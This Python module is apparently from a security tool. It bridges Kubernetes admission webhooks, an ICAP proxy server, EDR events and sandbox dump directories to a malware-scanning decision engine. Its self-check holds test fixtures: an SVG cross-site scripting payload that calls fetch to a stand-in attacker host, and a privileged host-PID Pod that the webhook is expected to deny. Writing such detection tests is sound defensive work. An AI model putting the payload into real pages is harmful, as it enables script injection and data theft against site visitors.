"""enforcement_adapters.py -- Thin Capture/Enforce -> toolgraph-sec Decide adapters.

Bridges battle-tested external capture & enforcement layers directly to toolgraph-sec's
sub-20ms `auto_deep_scan` decision engine without rebuilding kernels, proxies, or sandboxes:

  1. Kubernetes ValidatingAdmissionWebhook (`admission.k8s.io/v1`):
       `evaluate_k8s_admission_review(review_dict)` -> AdmissionReview response.
  2. Inline Proxy / ICAP 1.0 Gate (Squid / mitmproxy / Envoy ext_authz):
       `evaluate_inline_payload(raw_bytes, filename=...)` + `handle_icap_request(...)`
       + stdlib `serve_icap(host, port)` (RFC 3507 OPTIONS / RESPMOD / REQMOD).
  3. Endpoint / Sandbox Capture-Dir Post-Hook (PE-sieve / HollowsHunter / Velociraptor / CAPE):
       `evaluate_capture_dir(capture_dir)` -> SHA-256-deduplicated canonical verdict envelope.

Default inline policy: fail-open with explicit audit headers / K8s `warnings[]`
(`block` denies; `warn` allows with warning; internal timeout/error fails open with audit tag).
Pass `fail_closed=True` and/or `block_on_warn=True` for strict enforcement environments.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import socketserver
import sys
import tempfile
import threading
import time
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import models
import universal_artifact_router as uar

__all__ = [
    "SCHEMA_VERSION",
    "evaluate_capture_dir",
    "evaluate_edr_event",
    "evaluate_inline_payload",
    "evaluate_k8s_admission_review",
    "handle_icap_request",
    "serve_icap",
    "start_icap_background",
]

SCHEMA_VERSION = "rewb.enforcement_adapters.v1"
_MAX_INLINE_BYTES = 64 * 1024 * 1024
_DEFAULT_CAPTURE_EXTS = frozenset({
    ".exe", ".dll", ".sys", ".so", ".elf", ".dylib", ".bin", ".shc", ".dmp",
    ".apk", ".ipa", ".zip", ".tar", ".gz", ".pdf", ".doc", ".docx", ".xls",
    ".xlsx", ".ps1", ".vbs", ".js", ".py", ".sh", ".bat", ".eml", ".svg",
    ".sol", ".yaml", ".yml", ".tf", ".sqlite", ".db", ".dat",
})


def _utc_now() -> str:
    return datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")


def _safe_filename(raw: str | None, default: str = "payload.bin") -> str:
    base = models.strip_host_path(str(raw or "").strip())
    cleaned = "".join(ch if (ch.isalnum() or ch in "._-") else "_" for ch in base).strip("._")
    return cleaned or default


def _verdict_decision(scan_out: dict[str, Any]) -> tuple[str, list[str]]:
    v = scan_out.get("verdict")
    if isinstance(v, dict):
        decision = str(v.get("decision") or v.get("verdict") or "allow").lower()
        reasons = [str(r) for r in (v.get("reasons") or []) if r]
        return decision, reasons
    return str(v or "allow").lower(), []


def _enforce_policy(
    decision: str,
    *,
    fail_closed: bool = False,
    block_on_warn: bool = False,
    errored: bool = False,
) -> bool:
    """Return True if the request/payload should be ALLOWED, False if DENIED."""
    if errored:
        return not fail_closed
    if decision == "block":
        return False
    return not (decision == "warn" and block_on_warn)


def _object_to_yaml(obj: dict[str, Any]) -> str:
    try:
        import yaml  # noqa: PLC0415

        return yaml.safe_dump(obj, sort_keys=False)
    except Exception:  # noqa: BLE001
        return json.dumps(obj, indent=2, sort_keys=False)


# ---------------------------------------------------------------------------
# 1. Kubernetes ValidatingAdmissionWebhook (admission.k8s.io/v1)
# ---------------------------------------------------------------------------


def evaluate_k8s_admission_review(
    review: dict[str, Any],
    *,
    budget_s: float = 10.0,
    fail_closed: bool = False,
    block_on_warn: bool = False,
) -> dict[str, Any]:
    """Evaluate a Kubernetes AdmissionReview v1 request and return an AdmissionReview response."""
    started = time.perf_counter()
    req = review.get("request") if isinstance(review, dict) else None
    if not isinstance(req, dict):
        raise ValueError("AdmissionReview missing 'request' object")

    uid = str(req.get("uid") or "")
    obj = req.get("object")
    if not isinstance(obj, dict):
        raise ValueError("AdmissionReview request missing 'object' dict")

    kind_info = req.get("kind") if isinstance(req.get("kind"), dict) else {}
    kind_name = str(obj.get("kind") or kind_info.get("kind") or "Resource")
    meta = obj.get("metadata") if isinstance(obj.get("metadata"), dict) else {}
    res_name = _safe_filename(str(meta.get("name") or req.get("name") or kind_name.lower()), "k8s_object")

    errored = False
    error_note = ""
    decision = "allow"
    reasons: list[str] = []
    findings: list[dict[str, Any]] = []

    try:
        yaml_text = _object_to_yaml(obj)
        with tempfile.TemporaryDirectory(prefix="tg_k8s_") as tmp:
            manifest_path = Path(tmp) / f"{res_name}.yaml"
            manifest_path.write_text(yaml_text, encoding="utf-8")
            scan_out = uar.auto_deep_scan(str(manifest_path), budget_s=float(budget_s))
        decision, reasons = _verdict_decision(scan_out)
        raw_findings = scan_out.get("findings")
        if isinstance(raw_findings, dict):
            raw_findings = raw_findings.get("items") or []
        findings = [
            models.normalize_finding(f, "k8s_admission").model_dump()
            for f in (raw_findings or [])
            if isinstance(f, (dict, models.Finding))
        ]
    except Exception as exc:  # noqa: BLE001
        errored = True
        error_note = f"{type(exc).__name__}: {exc}"

    allowed = _enforce_policy(
        decision,
        fail_closed=fail_closed,
        block_on_warn=block_on_warn,
        errored=errored,
    )
    elapsed_ms = round((time.perf_counter() - started) * 1000.0, 3)

    rule_ids = sorted({f["rule"] for f in findings if f.get("rule")})
    response: dict[str, Any] = {
        "uid": uid,
        "allowed": allowed,
        "auditAnnotations": {
            "tool-graph.io/verdict": "error" if errored else decision,
            "tool-graph.io/elapsed-ms": str(elapsed_ms),
            "tool-graph.io/rules": ",".join(rule_ids[:16]),
            "tool-graph.io/policy": "fail-closed" if fail_closed else "fail-open",
        },
    }
    if not allowed:
        reason_text = ", ".join(reasons[:8] or rule_ids[:8]) or error_note or "policy_denied"
        response["status"] = {
            "code": 403,
            "reason": "Forbidden",
            "message": f"toolgraph-sec denied {kind_name}/{res_name} ({decision}): {reason_text}",
        }
    elif decision == "warn" and (reasons or rule_ids):
        response["warnings"] = [
            f"toolgraph-sec warn on {kind_name}/{res_name}: {', '.join((reasons or rule_ids)[:8])}"
        ]
    elif errored:
        response["warnings"] = [f"toolgraph-sec fail-open error: {error_note}"]

    return {
        "apiVersion": str(review.get("apiVersion") or "admission.k8s.io/v1"),
        "kind": "AdmissionReview",
        "response": response,
    }


# ---------------------------------------------------------------------------
# 2. Inline Proxy / ICAP 1.0 Gate (Squid / mitmproxy / Envoy)
# ---------------------------------------------------------------------------


def evaluate_inline_payload(
    raw_bytes: bytes,
    *,
    filename: str = "payload.bin",
    budget_s: float = 10.0,
    fail_closed: bool = False,
    block_on_warn: bool = False,
) -> dict[str, Any]:
    """Scan an in-memory HTTP/Proxy/ICAP payload and return an inline enforcement decision."""
    started = time.perf_counter()
    if not isinstance(raw_bytes, (bytes, bytearray)):
        raise TypeError("raw_bytes must be bytes")
    if len(raw_bytes) > _MAX_INLINE_BYTES:
        raise ValueError(f"payload exceeds max inline cap ({_MAX_INLINE_BYTES} bytes)")

    safe_name = _safe_filename(filename, "payload.bin")
    sha256 = hashlib.sha256(raw_bytes).hexdigest()

    errored = False
    error_note = ""
    decision = "allow"
    reasons: list[str] = []
    findings: list[dict[str, Any]] = []

    try:
        with tempfile.TemporaryDirectory(prefix="tg_inline_") as tmp:
            target = Path(tmp) / safe_name
            target.write_bytes(bytes(raw_bytes))
            scan_out = uar.auto_deep_scan(str(target), budget_s=float(budget_s))
        decision, reasons = _verdict_decision(scan_out)
        raw_findings = scan_out.get("findings")
        if isinstance(raw_findings, dict):
            raw_findings = raw_findings.get("items") or []
        findings = [
            models.normalize_finding(f, "inline_proxy").model_dump()
            for f in (raw_findings or [])
            if isinstance(f, (dict, models.Finding))
        ]
    except Exception as exc:  # noqa: BLE001
        errored = True
        error_note = f"{type(exc).__name__}: {exc}"

    allowed = _enforce_policy(
        decision,
        fail_closed=fail_closed,
        block_on_warn=block_on_warn,
        errored=errored,
    )
    elapsed_ms = round((time.perf_counter() - started) * 1000.0, 3)
    rule_ids = sorted({f["rule"] for f in findings if f.get("rule")})
    headers: dict[str, str] = {
        "X-ToolGraph-Verdict": "error" if errored else decision,
        "X-ToolGraph-SHA256": sha256,
        "X-ToolGraph-Elapsed-Ms": str(elapsed_ms),
    }
    if rule_ids:
        headers["X-ToolGraph-Rules"] = ",".join(rule_ids[:16])
    if decision == "warn" and allowed:
        headers["X-ToolGraph-Warn"] = ",".join((reasons or rule_ids)[:8]) or "warn"
    if errored:
        headers["X-ToolGraph-Error"] = error_note[:160]

    return {
        "schema_version": SCHEMA_VERSION,
        "allowed": allowed,
        "verdict": "error" if errored else decision,
        "http_status": 200 if allowed else 403,
        "filename": safe_name,
        "sha256": sha256,
        "bytes": len(raw_bytes),
        "reasons": reasons,
        "headers": headers,
        "findings": findings,
        "elapsed_ms": elapsed_ms,
        "timestamp_utc": _utc_now(),
    }


def _decode_chunked_body(blob: bytes) -> bytes:
    out = bytearray()
    pos = 0
    n = len(blob)
    while pos < n:
        crlf = blob.find(b"\r\n", pos)
        if crlf == -1:
            break
        size_tok = blob[pos:crlf].split(b";", 1)[0].strip()
        if not size_tok:
            break
        try:
            chunk_len = int(size_tok, 16)
        except ValueError:
            break
        pos = crlf + 2
        if chunk_len == 0:
            break
        out.extend(blob[pos : pos + chunk_len])
        pos += chunk_len + 2
    return bytes(out)


def _parse_icap_encapsulated(encap_hdr: str) -> dict[str, int]:
    offsets: dict[str, int] = {}
    for part in encap_hdr.split(","):
        if "=" in part:
            k, v = part.strip().split("=", 1)
            try:
                offsets[k.strip().lower()] = int(v.strip())
            except ValueError:
                continue
    return offsets


def _extract_filename_from_http_headers(http_hdrs: bytes) -> str:
    text = http_hdrs.decode("latin-1", errors="replace")
    for line in text.splitlines():
        low = line.lower()
        if low.startswith("content-disposition:") and "filename=" in low:
            raw = line.split("filename=", 1)[1].strip().strip('"').strip("'")
            if raw:
                return _safe_filename(raw)
        if low.startswith(("get ", "post ", "put ")):
            parts = line.split()
            if len(parts) >= 2:
                path_part = parts[1].split("?", 1)[0].rstrip("/")
                if "/" in path_part and "." in path_part.rsplit("/", 1)[-1]:
                    return _safe_filename(path_part.rsplit("/", 1)[-1])
    return "payload.bin"


def handle_icap_request(
    raw_request: bytes,
    *,
    budget_s: float = 10.0,
    fail_closed: bool = False,
    block_on_warn: bool = False,
) -> bytes:
    """Handle a single RFC 3507 ICAP/1.0 request (OPTIONS, RESPMOD, REQMOD)."""
    sep = raw_request.find(b"\r\n\r\n")
    if sep == -1:
        return b"ICAP/1.0 400 Bad Request\r\nEncapsulated: null-body=0\r\n\r\n"

    head_lines = raw_request[:sep].decode("latin-1", errors="replace").split("\r\n")
    if not head_lines:
        return b"ICAP/1.0 400 Bad Request\r\nEncapsulated: null-body=0\r\n\r\n"

    req_parts = head_lines[0].split()
    method = req_parts[0].upper() if req_parts else ""
    hdrs: dict[str, str] = {}
    for ln in head_lines[1:]:
        if ":" in ln:
            k, v = ln.split(":", 1)
            hdrs[k.strip().lower()] = v.strip()

    if method == "OPTIONS":
        return (
            b"ICAP/1.0 200 OK\r\n"
            b"Methods: RESPMOD, REQMOD\r\n"
            b'ISTag: "toolgraph-sec-7.2.0"\r\n'
            b"Service: toolgraph-sec Inline ICAP Decision Engine\r\n"
            b"Allow: 204\r\n"
            b"Encapsulated: null-body=0\r\n"
            b"\r\n"
        )

    if method not in {"RESPMOD", "REQMOD"}:
        return b"ICAP/1.0 405 Method Not Allowed\r\nEncapsulated: null-body=0\r\n\r\n"

    rest = raw_request[sep + 4 :]
    encap = _parse_icap_encapsulated(hdrs.get("encapsulated", ""))
    body_key = "res-body" if "res-body" in encap else ("req-body" if "req-body" in encap else None)
    if body_key is None:
        return b"ICAP/1.0 204 No Modifications Needed\r\nISTag: \"toolgraph-sec-7.2.0\"\r\n\r\n"

    body_off = encap[body_key]
    http_hdr_blob = rest[:body_off]
    payload = _decode_chunked_body(rest[body_off:])
    filename = _safe_filename(hdrs.get("x-filename") or _extract_filename_from_http_headers(http_hdr_blob))

    result = evaluate_inline_payload(
        payload,
        filename=filename,
        budget_s=budget_s,
        fail_closed=fail_closed,
        block_on_warn=block_on_warn,
    )
    extra_hdrs = "".join(f"{k}: {v}\r\n" for k, v in result["headers"].items()).encode("latin-1")

    if result["allowed"]:
        return (
            b"ICAP/1.0 204 No Modifications Needed\r\n"
            b'ISTag: "toolgraph-sec-7.2.0"\r\n'
            + extra_hdrs
            + b"\r\n"
        )

    body_json = json.dumps(
        {
            "blocked_by": "toolgraph-sec",
            "verdict": result["verdict"],
            "filename": result["filename"],
            "sha256": result["sha256"],
            "reasons": result["reasons"],
        },
        separators=(",", ":"),
    ).encode("utf-8")
    http_resp = (
        b"HTTP/1.1 403 Forbidden\r\n"
        b"Content-Type: application/json\r\n"
        + f"Content-Length: {len(body_json)}\r\n".encode("ascii")
        + b"\r\n"
    )
    chunk = f"{len(body_json):x}\r\n".encode("ascii") + body_json + b"\r\n0\r\n\r\n"
    return (
        b"ICAP/1.0 200 OK\r\n"
        b'ISTag: "toolgraph-sec-7.2.0"\r\n'
        + extra_hdrs
        + f"Encapsulated: res-hdr=0, res-body={len(http_resp)}\r\n".encode("ascii")
        + b"\r\n"
        + http_resp
        + chunk
    )


class _ICAPHandler(socketserver.BaseRequestHandler):
    def handle(self) -> None:
        self.request.settimeout(5.0)
        buf = bytearray()
        while len(buf) < _MAX_INLINE_BYTES:
            try:
                chunk = self.request.recv(65536)
            except OSError:
                break
            if not chunk:
                break
            buf.extend(chunk)
            if b"\r\n\r\n" in buf:
                if buf.startswith(b"OPTIONS "):
                    break
                if b"\r\n0\r\n\r\n" in buf or buf.endswith(b"0\r\n\r\n"):
                    break
        if buf:
            resp = handle_icap_request(
                bytes(buf),
                budget_s=getattr(self.server, "budget_s", 10.0),
                fail_closed=getattr(self.server, "fail_closed", False),
                block_on_warn=getattr(self.server, "block_on_warn", False),
            )
            self.request.sendall(resp)


class _ReusableICAPServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def start_icap_background(
    host: str = "127.0.0.1",
    port: int = 0,
    *,
    budget_s: float = 10.0,
    fail_closed: bool = False,
    block_on_warn: bool = False,
) -> tuple[_ReusableICAPServer, threading.Thread, int]:
    """Start a background ICAP/1.0 server and return (server, thread, bound_port)."""
    srv = _ReusableICAPServer((host, port), _ICAPHandler)
    srv.budget_s = budget_s  # type: ignore[attr-defined]
    srv.fail_closed = fail_closed  # type: ignore[attr-defined]
    srv.block_on_warn = block_on_warn  # type: ignore[attr-defined]
    bound_port = int(srv.server_address[1])
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv, t, bound_port


def serve_icap(
    host: str = "127.0.0.1",
    port: int = 1344,
    *,
    budget_s: float = 10.0,
    fail_closed: bool = False,
    block_on_warn: bool = False,
) -> None:
    """Run a blocking RFC 3507 ICAP/1.0 server for Squid/proxy inline scanning."""
    srv = _ReusableICAPServer((host, port), _ICAPHandler)
    srv.budget_s = budget_s  # type: ignore[attr-defined]
    srv.fail_closed = fail_closed  # type: ignore[attr-defined]
    srv.block_on_warn = block_on_warn  # type: ignore[attr-defined]
    try:
        srv.serve_forever()
    finally:
        srv.server_close()


# ---------------------------------------------------------------------------
# 3. Capture-Dir Post-Hook (PE-sieve / HollowsHunter / Velociraptor / CAPE)
# ---------------------------------------------------------------------------


def _detect_capture_source(root: Path) -> str:
    if (root / "dump_report.json").is_file() or (root / "scan_report.json").is_file():
        return "pe_sieve_or_hollows_hunter"
    if (root / "report.json").is_file() and (root / "dropped").is_dir():
        return "cape_or_cuckoo_sandbox"
    if any(root.glob("*.velociraptor.json")):
        return "velociraptor"
    return "generic_capture_dir"


def _parse_capture_report_summary(root: Path, source_format: str) -> dict[str, Any]:
    """Extract sanitized summary metadata from PE-sieve/HollowsHunter or CAPE report JSON."""
    summary: dict[str, Any] = {}
    if source_format == "pe_sieve_or_hollows_hunter":
        for name in ("dump_report.json", "scan_report.json"):
            rp = root / name
            if rp.is_file():
                try:
                    doc = json.loads(rp.read_text(encoding="utf-8", errors="replace"))
                    if isinstance(doc, dict):
                        for k in ("pid", "implanted_pe", "replaced", "hooked", "dumped", "total_dumped"):
                            if k in doc:
                                summary[k] = doc[k]
                        scanned = doc.get("scanned")
                        if isinstance(scanned, dict):
                            summary["scanned_total"] = scanned.get("total")
                            summary["scanned_suspicious"] = scanned.get("suspicious")
                except (OSError, ValueError):
                    pass
    elif source_format == "cape_or_cuckoo_sandbox":
        rp = root / "report.json"
        if rp.is_file():
            try:
                doc = json.loads(rp.read_text(encoding="utf-8", errors="replace"))
                if isinstance(doc, dict):
                    info = doc.get("info") if isinstance(doc.get("info"), dict) else {}
                    if "score" in info:
                        summary["sandbox_score"] = info["score"]
                    sigs = doc.get("signatures")
                    if isinstance(sigs, list):
                        summary["signature_names"] = [
                            str(s.get("name")) for s in sigs[:12] if isinstance(s, dict) and s.get("name")
                        ]
            except (OSError, ValueError):
                pass
    return summary


# ---------------------------------------------------------------------------
# 4. Pre-Exec / EDR Event Consumer (Falco / Tetragon / Wazuh)
# ---------------------------------------------------------------------------


def _parse_edr_event(event: dict[str, Any]) -> dict[str, Any]:
    """Normalize Falco, Tetragon, or Wazuh process-execution JSON into a common record."""
    if not isinstance(event, dict):
        raise ValueError("EDR event must be a JSON object")

    # Tetragon: {"process_exec": {"process": {"binary": "...", "pid": 123, ...}, "parent": {...}}}
    if isinstance(event.get("process_exec"), dict):
        pe = event["process_exec"]
        proc = pe.get("process") if isinstance(pe.get("process"), dict) else {}
        parent = pe.get("parent") if isinstance(pe.get("parent"), dict) else {}
        return {
            "source_engine": "tetragon",
            "binary_path": str(proc.get("binary") or ""),
            "pid": proc.get("pid"),
            "parent_binary": str(parent.get("binary") or ""),
            "rule_name": str(pe.get("policy_name") or "tetragon.process_exec"),
        }

    # Falco: {"rule": "...", "output_fields": {"proc.exepath": "...", "proc.pid": 123, "proc.pname": "..."}}
    if isinstance(event.get("output_fields"), dict):
        of = event["output_fields"]
        return {
            "source_engine": "falco",
            "binary_path": str(of.get("proc.exepath") or of.get("fd.name") or ""),
            "pid": of.get("proc.pid"),
            "parent_binary": str(of.get("proc.pname") or ""),
            "rule_name": str(event.get("rule") or "falco.event"),
        }

    # Wazuh: {"rule": {"id": "..."}, "data": {"win": {"eventdata": {"image": "..."}}}} or syscheck.path
    if isinstance(event.get("rule"), dict) or isinstance(event.get("syscheck"), dict):
        data = event.get("data") if isinstance(event.get("data"), dict) else {}
        win = data.get("win") if isinstance(data.get("win"), dict) else {}
        evd = win.get("eventdata") if isinstance(win.get("eventdata"), dict) else {}
        sc = event.get("syscheck") if isinstance(event.get("syscheck"), dict) else {}
        rule_obj = event.get("rule") if isinstance(event.get("rule"), dict) else {}
        return {
            "source_engine": "wazuh",
            "binary_path": str(evd.get("image") or sc.get("path") or data.get("path") or ""),
            "pid": evd.get("processId"),
            "parent_binary": str(evd.get("parentImage") or ""),
            "rule_name": str(rule_obj.get("description") or rule_obj.get("id") or "wazuh.alert"),
        }

    # Generic fallback: {"binary": "..." / "path": "..."}
    return {
        "source_engine": str(event.get("source") or "generic_edr"),
        "binary_path": str(event.get("binary") or event.get("path") or event.get("target") or ""),
        "pid": event.get("pid"),
        "parent_binary": str(event.get("parent") or ""),
        "rule_name": str(event.get("rule") or "edr.event"),
    }


def evaluate_edr_event(
    event: dict[str, Any],
    *,
    budget_s: float = 10.0,
    fail_closed: bool = False,
    block_on_warn: bool = False,
) -> dict[str, Any]:
    """Evaluate a Falco / Tetragon / Wazuh process-exec event via toolgraph-sec."""
    started = time.perf_counter()
    parsed = _parse_edr_event(event)
    raw_path = parsed["binary_path"].strip()
    safe_bin = _safe_filename(raw_path, "unknown_binary")
    safe_parent = _safe_filename(parsed["parent_binary"], "") if parsed["parent_binary"] else ""

    path_accessible = bool(raw_path) and Path(raw_path).is_file()
    decision = "allow"
    reasons: list[str] = []
    findings: list[dict[str, Any]] = []
    errored = False
    error_note = ""

    if path_accessible:
        try:
            scan_out = uar.auto_deep_scan(raw_path, budget_s=float(budget_s))
            decision, reasons = _verdict_decision(scan_out)
            raw_findings = scan_out.get("findings")
            if isinstance(raw_findings, dict):
                raw_findings = raw_findings.get("items") or []
            findings = [
                models.normalize_finding(f, f"edr:{parsed['source_engine']}").model_dump()
                for f in (raw_findings or [])
                if isinstance(f, (dict, models.Finding))
            ]
        except Exception as exc:  # noqa: BLE001
            errored = True
            error_note = f"{type(exc).__name__}: {exc}"

    allowed = _enforce_policy(
        decision,
        fail_closed=fail_closed,
        block_on_warn=block_on_warn,
        errored=errored,
    )
    recommended = "kill_and_quarantine" if not allowed else ("alert" if decision == "warn" else "allow")
    elapsed_ms = round((time.perf_counter() - started) * 1000.0, 3)

    envelope = models.normalize_verdict_envelope({
        "route": {
            "target": safe_bin,
            "kind": "edr_event",
            "source_engine": parsed["source_engine"],
        },
        "findings": findings,
        "verdict": {
            "decision": "error" if errored else decision,
            "reasons": reasons[:16],
            "severity_counts": {
                "high": sum(1 for f in findings if f.get("severity") == "high"),
                "medium": sum(1 for f in findings if f.get("severity") == "medium"),
                "low": sum(1 for f in findings if f.get("severity") == "low"),
                "info": sum(1 for f in findings if f.get("severity") == "info"),
            },
        },
        "execution": {
            "elapsed_s": round(elapsed_ms / 1000.0, 4),
            "timestamp_utc": _utc_now(),
            "path_accessible": path_accessible,
        },
    })
    envelope["edr_meta"] = {
        "schema_version": SCHEMA_VERSION,
        "source_engine": parsed["source_engine"],
        "rule_name": parsed["rule_name"],
        "pid": parsed["pid"],
        "binary": safe_bin,
        "parent_binary": safe_parent,
        "path_accessible": path_accessible,
        "allowed": allowed,
        "recommended_action": recommended,
        "elapsed_ms": elapsed_ms,
        **({"error": error_note} if errored else {}),
    }
    return envelope


def evaluate_capture_dir(
    capture_dir: str | Path,
    *,
    budget_s: float = 15.0,
    max_files: int = 32,
) -> dict[str, Any]:
    """Triage a PE-sieve / HollowsHunter / Velociraptor / CAPE dump directory.

    Deduplicates dumped memory regions/files by SHA-256, runs `auto_deep_scan`,
    and returns a canonical 4-key verdict envelope (`route`, `findings`, `verdict`, `execution`)
    plus `capture_meta` with zero host-path PII.
    """
    started = time.perf_counter()
    root = Path(capture_dir)
    if not root.is_dir():
        raise FileNotFoundError(f"capture directory not found: {root.name}")

    source_format = _detect_capture_source(root)
    seen_sha: set[str] = set()
    all_findings: list[dict[str, Any]] = []
    scanned_items: list[dict[str, Any]] = []
    blocked_files: list[str] = []
    skipped_meta = {"dump_report.json", "scan_report.json", "report.json"}

    candidates = sorted(p for p in root.rglob("*") if p.is_file() and p.name not in skipped_meta)
    for fp in candidates:
        if len(scanned_items) >= max_files:
            break
        if fp.suffix.lower() not in _DEFAULT_CAPTURE_EXTS and fp.stat().st_size > _MAX_INLINE_BYTES:
            continue
        try:
            data = fp.read_bytes()
        except OSError:
            continue
        if not data or len(data) > _MAX_INLINE_BYTES:
            continue
        sha = hashlib.sha256(data).hexdigest()
        if sha in seen_sha:
            continue
        seen_sha.add(sha)

        scan_out = uar.auto_deep_scan(str(fp), budget_s=float(budget_s))
        decision, reasons = _verdict_decision(scan_out)
        safe_name = _safe_filename(fp.name)
        if decision == "block":
            blocked_files.append(safe_name)

        raw_findings = scan_out.get("findings")
        if isinstance(raw_findings, dict):
            raw_findings = raw_findings.get("items") or []
        for f in raw_findings or []:
            if isinstance(f, (dict, models.Finding)):
                norm = models.normalize_finding(f, f"capture:{source_format}").model_dump()
                norm.setdefault("evidence", {})["capture_artifact"] = safe_name
                norm["evidence"]["capture_sha256"] = sha
                all_findings.append(norm)

        scanned_items.append({
            "artifact": safe_name,
            "sha256": sha,
            "bytes": len(data),
            "verdict": decision,
            "reasons": reasons[:8],
        })

    high_n = sum(1 for f in all_findings if f.get("severity") == "high")
    med_n = sum(1 for f in all_findings if f.get("severity") == "medium")
    low_n = sum(1 for f in all_findings if f.get("severity") == "low")
    info_n = sum(1 for f in all_findings if f.get("severity") == "info")
    overall = "block" if (high_n >= 1 or blocked_files) else ("warn" if med_n >= 2 else "allow")
    elapsed_s = round(time.perf_counter() - started, 4)

    envelope = models.normalize_verdict_envelope({
        "route": {
            "target": _safe_filename(root.name, "capture_dir"),
            "kind": "capture_dir",
            "source_format": source_format,
        },
        "findings": all_findings,
        "verdict": {
            "decision": overall,
            "reasons": sorted({f["rule"] for f in all_findings if f.get("severity") in {"high", "medium"}})[:16],
            "severity_counts": {"high": high_n, "medium": med_n, "low": low_n, "info": info_n},
        },
        "execution": {
            "elapsed_s": elapsed_s,
            "timestamp_utc": _utc_now(),
            "files_scanned": len(scanned_items),
            "unique_sha256": len(seen_sha),
        },
    })
    envelope["capture_meta"] = {
        "schema_version": SCHEMA_VERSION,
        "source_format": source_format,
        "report_summary": _parse_capture_report_summary(root, source_format),
        "files_scanned": len(scanned_items),
        "unique_sha256": len(seen_sha),
        "blocked_files": blocked_files,
        "items": scanned_items,
    }
    return envelope


def _self_check() -> dict[str, Any]:
    # 1. K8s AdmissionReview: benign Deployment vs privileged Pod
    benign_rev = {
        "apiVersion": "admission.k8s.io/v1",
        "kind": "AdmissionReview",
        "request": {
            "uid": "uid-benign-1",
            "kind": {"kind": "Deployment"},
            "object": {
                "apiVersion": "apps/v1",
                "kind": "Deployment",
                "metadata": {"name": "web"},
                "spec": {
                    "template": {
                        "spec": {
                            "containers": [
                                {
                                    "name": "app",
                                    "image": "nginx:1.25.3",
                                    "securityContext": {"runAsNonRoot": True, "readOnlyRootFilesystem": True},
                                }
                            ]
                        }
                    }
                },
            },
        },
    }
    priv_rev = {
        "apiVersion": "admission.k8s.io/v1",
        "kind": "AdmissionReview",
        "request": {
            "uid": "uid-priv-2",
            "kind": {"kind": "Pod"},
            "object": {
                "apiVersion": "v1",
                "kind": "Pod",
                "metadata": {"name": "pwn"},
                "spec": {
                    "hostPID": True,
                    "containers": [
                        {
                            "name": "root",
                            "image": "alpine:latest",
                            "securityContext": {"privileged": True},
                        }
                    ],
                },
            },
        },
    }
    r_ok = evaluate_k8s_admission_review(benign_rev)
    r_bad = evaluate_k8s_admission_review(priv_rev)
    assert r_ok["response"]["allowed"] is True, r_ok
    assert r_bad["response"]["allowed"] is False and r_bad["response"]["status"]["code"] == 403, r_bad

    # 2. ICAP OPTIONS + RESPMOD
    opt = handle_icap_request(b"OPTIONS icap://127.0.0.1/respmod ICAP/1.0\r\nHost: 127.0.0.1\r\n\r\n")
    assert b"ICAP/1.0 200 OK" in opt and b"RESPMOD" in opt

    svg_xss = b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>fetch("http://evil.test")</script></svg>'
    http_hdr = b"HTTP/1.1 200 OK\r\nContent-Type: image/svg+xml\r\nContent-Disposition: attachment; filename=\"bad.svg\"\r\n\r\n"
    chunk = f"{len(svg_xss):x}\r\n".encode("ascii") + svg_xss + b"\r\n0\r\n\r\n"
    req = (
        b"RESPMOD icap://127.0.0.1/respmod ICAP/1.0\r\n"
        + f"Encapsulated: res-hdr=0, res-body={len(http_hdr)}\r\n".encode("ascii")
        + b"\r\n"
        + http_hdr
        + chunk
    )
    icap_bad = handle_icap_request(req)
    assert b"ICAP/1.0 200 OK" in icap_bad and b"403 Forbidden" in icap_bad, icap_bad[:200]

    # 3. Capture-dir post-hook (PE-sieve style)
    with tempfile.TemporaryDirectory(prefix="tg_cap_self_") as tmp:
        d = Path(tmp)
        (d / "dump_report.json").write_text('{"pid": 1234, "dumped": 2}', encoding="utf-8")
        (d / "dump_a.svg").write_bytes(svg_xss)
        (d / "dump_dup.svg").write_bytes(svg_xss)  # duplicate SHA-256
        cap = evaluate_capture_dir(d)
        assert cap["capture_meta"]["source_format"] == "pe_sieve_or_hollows_hunter"
        assert cap["capture_meta"]["unique_sha256"] == 1
        assert cap["verdict"]["decision"] == "block"

    return {
        "schema_version": SCHEMA_VERSION,
        "pass": True,
        "k8s_benign_allowed": r_ok["response"]["allowed"],
        "k8s_priv_allowed": r_bad["response"]["allowed"],
        "icap_blocked_xss": True,
        "capture_dedup_sha256": 1,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="toolgraph-sec Enforcement & Capture Adapters")
    parser.add_argument("--self-check", action="store_true", help="Run offline self-check")
    sub = parser.add_subparsers(dest="cmd")

    p_k8s = sub.add_parser("k8s-validate", help="Evaluate AdmissionReview JSON from file or stdin")
    p_k8s.add_argument("input", nargs="?", default="-")
    p_k8s.add_argument("--fail-closed", action="store_true")
    p_k8s.add_argument("--block-on-warn", action="store_true")

    p_cap = sub.add_parser("capture-triage", help="Triage PE-sieve/HollowsHunter/CAPE dump directory")
    p_cap.add_argument("capture_dir")
    p_cap.add_argument("--max-files", type=int, default=32)

    p_icap = sub.add_parser("icap-serve", help="Run RFC 3507 ICAP/1.0 server")
    p_icap.add_argument("--host", default="127.0.0.1")
    p_icap.add_argument("--port", type=int, default=1344)
    p_icap.add_argument("--fail-closed", action="store_true")
    p_icap.add_argument("--block-on-warn", action="store_true")

    args = parser.parse_args(argv)
    if args.self_check:
        print(json.dumps(_self_check(), indent=2))
        return 0
    if args.cmd == "k8s-validate":
        raw = sys.stdin.read() if args.input == "-" else Path(args.input).read_text(encoding="utf-8")
        out = evaluate_k8s_admission_review(
            json.loads(raw),
            fail_closed=args.fail_closed,
            block_on_warn=args.block_on_warn,
        )
        print(json.dumps(out, indent=2))
        return 0 if out["response"]["allowed"] else 2
    if args.cmd == "capture-triage":
        out = evaluate_capture_dir(args.capture_dir, max_files=args.max_files)
        print(json.dumps(out, indent=2))
        return 0 if out["verdict"]["decision"] != "block" else 2
    if args.cmd == "icap-serve":
        serve_icap(
            args.host,
            args.port,
            fail_closed=args.fail_closed,
            block_on_warn=args.block_on_warn,
        )
        return 0
    parser.print_help()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
